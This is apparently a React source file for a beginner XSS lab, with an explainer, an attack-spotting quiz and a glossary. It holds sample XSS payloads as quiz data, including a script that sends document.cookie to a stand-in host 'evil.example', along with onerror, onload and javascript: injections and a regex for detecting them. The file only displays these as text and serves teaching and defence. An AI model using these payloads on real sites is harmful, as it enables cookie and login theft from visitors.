import { useMemo, useState } from "react";

/* Plain-English guide for the XSS lab. Nothing typed here is ever run: text is split into pieces and drawn as
   React text, and suspicious code is replaced by a warning label. */

type Piece = { t: string; code: boolean };
const CODE_RE = /(<script[\s\S]*?(?:<\/script>|$)|<[a-z][^>]*\son\w+\s*=[^>]*>|<[a-z][^>]*(?:javascript:)[^>]*>|javascript:[^\s]*|<iframe[^>]*>|<svg[^>]*\son\w+[^>]*>)/gi;
function pieces(s: string): Piece[] {
  const out: Piece[] = []; let last = 0;
  for (const m of s.matchAll(CODE_RE)) { const i = m.index ?? 0; if (i > last) out.push({ t: s.slice(last, i), code: false }); out.push({ t: m[0], code: true }); last = i + m[0].length; }
  if (last < s.length) out.push({ t: s.slice(last), code: false });
  return out;
}

const SAMPLES: { n: string; t: string }[] = [
  { n: "A friendly comment", t: "Great article, thanks for sharing!" },
  { n: "Script attack", t: "Nice post! <script>sendCookiesTo('evil.example')</script>" },
  { n: "Hidden in an image", t: "<img src=x onerror=\"stealLogin()\"> look at this" },
  { n: "Sneaky link", t: "Click <a href=\"javascript:stealLogin()\">here</a> for a prize" },
];

export function XssExplainer() {
  const [sel, setSel] = useState<string>(SAMPLES[1]!.n);
  const [text, setText] = useState(SAMPLES[1]!.t);
  const [posted, setPosted] = useState<string | null>(SAMPLES[1]!.t);
  const ps = useMemo(() => (posted === null ? [] : pieces(posted)), [posted]);
  const hasCode = ps.some((p) => p.code);
  return (
    <div className="nm-card">
      <h2>What is XSS, in plain words?</h2>
      <div className="sub">XSS (cross-site scripting) is when a website accidentally treats something a visitor <i>typed</i> as a program to <i>run</i>.</div>
      <div className="xg-flow">
        <div><b>1. Attacker types</b><span>A comment, a name, a search box. Instead of words, they type a small piece of code.</span></div>
        <i>→</i>
        <div><b>2. Site pastes it in</b><span>A careless site puts that text straight into its page, like any other content.</span></div>
        <i>→</i>
        <div><b>3. Visitors run it</b><span>Every visitor's browser obeys the code. It can steal logins or change what the page says.</span></div>
      </div>
      <h3 className="xg-h">Try it yourself</h3>
      <div className="xg-pick">{SAMPLES.map((s) => <button key={s.n} className={"mg-pill xg-tab" + (sel === s.n ? " on" : "")} aria-pressed={sel === s.n} onClick={() => { setSel(s.n); setText(s.t); setPosted(s.t); }}>{s.n}</button>)}</div>
      <div className="nm-row"><input className="nm-sel xg-in" value={text} onChange={(e) => setText(e.target.value)} aria-label="Comment to post" /><button className="nm-btn" onClick={() => setPosted(text)}>Post comment</button></div>
      {posted !== null && (
        <div className="xg-cmp">
          <div className="xg-box bad">
            <small>A site with no protection</small>
            <p>{ps.map((p, i) => p.code ? <span key={i} className="xg-code" title={p.t}>⚠ code would run here</span> : <span key={i}>{p.t}</span>)}</p>
            <em>{hasCode ? "This code would run in every visitor's browser. The attack works." : "Plain text. Nothing here is dangerous."}</em>
          </div>
          <div className="xg-box good">
            <small>This website</small>
            <p className="nm-mono">{posted}</p>
            <em>{hasCode ? "Shown as harmless text. The browser prints the characters instead of running them." : "Shown exactly as typed."}</em>
          </div>
        </div>
      )}
      <div className="nm-note">Nothing you type here is ever executed. The left box only simulates what a careless site would do. This site is protected three ways: it checks input, it prints everything as text, and its security policy tells the browser to refuse unexpected scripts. The sections below let you test those protections.</div>
    </div>
  );
}

const POOL: { t: string; bad: boolean; why: string }[] = [
  { t: "Loved the demo, very clear!", bad: false, why: "Ordinary words." },
  { t: "5 < 10 and 10 > 3", bad: false, why: "The < and > signs are just math, not a tag." },
  { t: "See you at 3pm :)", bad: false, why: "A smiley, nothing else." },
  { t: "<script>document.location='http://evil.example/?c='+document.cookie</script>", bad: true, why: "A script tag that sends your cookies to an attacker." },
  { t: "<img src=x onerror=alert(1)>", bad: true, why: "An image that fails to load, then runs code through onerror." },
  { t: "<a href=\"javascript:stealLogin()\">Free gift</a>", bad: true, why: "A link that runs code instead of opening a page." },
  { t: "<svg onload=alert(1)>", bad: true, why: "A picture tag that runs code the moment it loads." },
  { t: "Use Ctrl+C to copy, it's easy", bad: false, why: "Normal sentence." },
  { t: "<iframe src=\"javascript:alert(1)\"></iframe>", bad: true, why: "A hidden frame that runs code." },
  { t: "Price is $20 & worth it", bad: false, why: "An ampersand is harmless here." },
];
export function XssSpot() {
  const [round, setRound] = useState(() => [...POOL].sort(() => Math.random() - 0.5).slice(0, 6));
  const [i, setI] = useState(0); const [ans, setAns] = useState<boolean | null>(null); const [score, setScore] = useState(0);
  const done = i >= round.length; const cur = round[i];
  const pick = (bad: boolean) => { if (ans !== null || !cur) return; setAns(bad); if (bad === cur.bad) setScore((s) => s + 1); };
  const next = () => { setAns(null); setI((x) => x + 1); };
  const again = () => { setRound([...POOL].sort(() => Math.random() - 0.5).slice(0, 6)); setI(0); setAns(null); setScore(0); };
  return (
    <div className="nm-card">
      <h2>Spot the attack</h2>
      <div className="sub">Six comments are coming in. Is each one an attack or a safe comment? Round {Math.min(i + 1, round.length)} of {round.length} · score {score}</div>
      {!done && cur && (<>
        <div className="xg-msg nm-mono">{cur.t}</div>
        {ans === null ? <div className="nm-row"><button className="nm-btn" onClick={() => pick(true)}>Attack</button><button className="nm-btn ghost" onClick={() => pick(false)}>Safe</button></div>
          : <><p className={"lb-out big " + (ans === cur.bad ? "good" : "bad")}>{ans === cur.bad ? "Correct." : "Not quite."} This was {cur.bad ? "an attack" : "safe"}. {cur.why}</p><button className="nm-btn" onClick={next}>{i + 1 >= round.length ? "See score" : "Next"}</button></>}
      </>)}
      {done && <><p className="bg-verdict"><b>You got {score} of {round.length}.</b> The key giveaways are tags like script, img or svg combined with words such as onerror, onload or javascript:.</p><button className="nm-btn" onClick={again}>Play again</button></>}
    </div>
  );
}

const GL: [string, string][] = [
  ["XSS", "Cross-site scripting: a visitor's typed text gets run as code by the website."],
  ["Payload", "The attack text itself, such as a script someone types into a box."],
  ["Validator", "A checker that looks at input and rejects anything shaped like an attack."],
  ["Escaping", "Turning symbols like < into harmless characters, so the browser prints them instead of running them."],
  ["Content-Security-Policy", "A rule the site sends to the browser saying which scripts are allowed. Anything else is refused."],
  ["Defense layer", "One protection among several. If one misses an attack, the next one still stops it."],
];
export function XssGlossary() {
  const [open, setOpen] = useState<string | null>("Escaping");
  return (
    <div className="nm-card">
      <h2>Key terms, in plain English</h2>
      <div className="sub">New to this? Tap any term to see what it means.</div>
      <div className="bg-gl">{GL.map(([k, v]) => <button key={k} className={"bg-g" + (open === k ? " on" : "")} onClick={() => setOpen(open === k ? null : k)}><b>{k}</b>{open === k && <span>{v}</span>}</button>)}</div>
    </div>
  );
}
